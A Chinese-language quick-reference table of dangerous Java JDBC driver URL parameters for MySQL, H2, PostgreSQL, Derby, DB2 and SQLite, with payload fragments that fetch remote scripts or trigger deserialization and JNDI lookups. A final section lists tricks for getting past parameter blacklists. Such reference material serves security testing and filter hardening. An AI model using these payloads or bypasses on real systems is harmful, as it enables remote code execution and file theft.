# Java 危险 JDBC 驱动 URL 攻击面速查表

| 驱动 | 常见 Maven 坐标 | 危险 JDBC 参数 / 攻击面 | 危害 |
|---|---|---|---|
| **MySQL Connector/J** | `mysql:mysql-connector-java` / `com.mysql:mysql-connector-j` | `autoDeserialize=true` + `statementInterceptors` / `queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor`（8.x）或 `detectCustomCollations=true`（5.1.x）触发客户端反序列化；`allowLoadLocalInfile=true` 读取服务端任意文件 | **RCE（配 Gadget）/ 任意文件读取** |
| **H2 Database** | `com.h2database:h2` | `jdbc:h2:mem:test;TRACE_LEVEL_SYSTEM_OUT=3;INIT=RUNSCRIPT FROM 'http://...'` 或 `CREATE ALIAS` 执行任意 Java 代码；或 `INIT=CREATE TRIGGER` | **直接 RCE（无需额外 Gadget）** |
| **PostgreSQL** | `org.postgresql:postgresql` | `socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext&socketFactoryArg=http://...`（CVE-2022-21724，影响 `< 42.2.25 / 42.3.2`）；`loggerLevel=TRACE&loggerFile=...` 写任意文件 | **RCE / 任意文件写入** |
| **Apache Derby** | `org.apache.derby:derby` | `jdbc:derby:memory:x;create=true;traceDirectory=...` 或结合 `startMaster`/`slaveHost` 触发反序列化 | **RCE / 文件写入** |
| **IBM DB2** | `com.ibm.db2:jcc` | `clientRerouteServerListJNDIName=ldap://...` 触发二次 JNDI 注入 | **RCE（JNDI）** |
| **SQLite** | `org.xerial:sqlite-jdbc` | `jdbc:sqlite::resource:http://...` + `enable_load_extension`（老版本触发加载扩展/写文件） | **RCE / SSRF** |

## 常见绕过细节
- **黑名单参数名绕过**：MySQL 驱动会对部分参数做 URL 解码或大小写宽松匹配，拦截 `autoDeserialize` 可能被 `%61utoDeserialize` 或通过 `Properties` Map 传参绕过。
- **MySQL 负载均衡多 Host 绕过**：`jdbc:mysql:loadbalance://...` 或 `jdbc:mysql://(host=...,autoDeserialize=true)/db` 括号语法可绕过仅校验 `?` 的过滤逻辑！
